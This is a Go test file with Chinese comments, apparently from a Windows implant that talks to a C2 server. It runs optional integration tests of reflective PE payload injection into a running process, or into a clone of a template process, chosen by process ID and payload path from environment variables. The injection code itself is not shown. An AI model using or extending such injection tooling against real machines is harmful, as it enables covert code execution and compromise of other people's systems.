//go:build windows

package main

// 可选的 PE32 注入集成自测（默认跳过；由人工在测试机设置环境变量执行）：
//
//	XT_PE32_TARGET_PID=<运行中的 32 位目标 PID> XT_PE32_PAYLOAD=<386 PE 路径>
//	XT_PE32_CLONE_TEMPLATE_PID=<32 位模板 PID> XT_PE32_CLONE_PAYLOAD=<386 PE 路径>
//
// 不依赖 C2，用于在部署前验证 x64→x86（amd64 构建）与 x86→x86（386 构建）的
// PE32 反射加载/克隆链路。

import (
	"os"
	"strconv"
	"testing"
)

func envPE32Payload(t *testing.T, pidKey, payloadKey string) (int, []byte) {
	t.Helper()
	pidStr := os.Getenv(pidKey)
	payloadPath := os.Getenv(payloadKey)
	if pidStr == "" || payloadPath == "" {
		t.Skipf("未设置 %s / %s，跳过", pidKey, payloadKey)
	}
	pid, err := strconv.Atoi(pidStr)
	if err != nil || pid <= 0 {
		t.Fatalf("%s 非法：%q", pidKey, pidStr)
	}
	data, err := os.ReadFile(payloadPath)
	if err != nil {
		t.Fatalf("读取载荷 %s 失败：%v", payloadPath, err)
	}
	return pid, data
}

func TestInjectPE32Integration(t *testing.T) {
	pid, data := envPE32Payload(t, "XT_PE32_TARGET_PID", "XT_PE32_PAYLOAD")
	if err := injectPEPayload(pid, data); err != nil {
		t.Fatalf("injectPEPayload(pid=%d) 失败：%v", pid, err)
	}
}

func TestCloneInjectPE32Integration(t *testing.T) {
	tmpl, data := envPE32Payload(t, "XT_PE32_CLONE_TEMPLATE_PID", "XT_PE32_CLONE_PAYLOAD")
	if err := cloneAndInjectPE32(tmpl, data); err != nil {
		t.Fatalf("cloneAndInjectPE32(template=%d) 失败：%v", tmpl, err)
	}
}

// 通用 PE 载荷派发自测（可测 PE32 或 PE32+；amd64 构建两者都支持，386 构建只
// 允许 PE32）。用于验证重构后的 injectPEPayload/cloneAndInjectPE 派发没有破坏
// 原有 x64 路径。
func TestInjectPEPayloadIntegration(t *testing.T) {
	pid, data := envPE32Payload(t, "XT_INJECT_PE_PID", "XT_INJECT_PE_PAYLOAD")
	if err := injectPEPayload(pid, data); err != nil {
		t.Fatalf("injectPEPayload(pid=%d) 失败：%v", pid, err)
	}
}

func TestCloneAndInjectPEIntegration(t *testing.T) {
	tmpl, data := envPE32Payload(t, "XT_CLONE_PE_TEMPLATE_PID", "XT_CLONE_PE_PAYLOAD")
	if err := cloneAndInjectPE(tmpl, data); err != nil {
		t.Fatalf("cloneAndInjectPE(template=%d) 失败：%v", tmpl, err)
	}
}
